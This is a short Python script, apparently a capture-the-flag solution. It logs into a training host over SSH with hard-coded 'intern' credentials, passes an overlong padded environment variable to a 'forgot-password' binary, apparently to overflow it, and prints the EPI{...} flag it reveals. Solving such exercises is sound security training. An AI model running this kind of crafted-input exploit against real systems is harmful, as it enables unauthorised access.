import paramiko
import sys
import re

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    stdin, stdout, stderr = client.exec_command("export DEHASH=<redacted-hash>aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaamanagement && /opt/intern/forgot-password")
    stdin.flush()
    result = stdout.read().decode('utf-8')
    match = re.search(r"EPI\{[^}]+\}", result)
    if (match):
        print(match.group(0))

if __name__ == "__main__":
    main()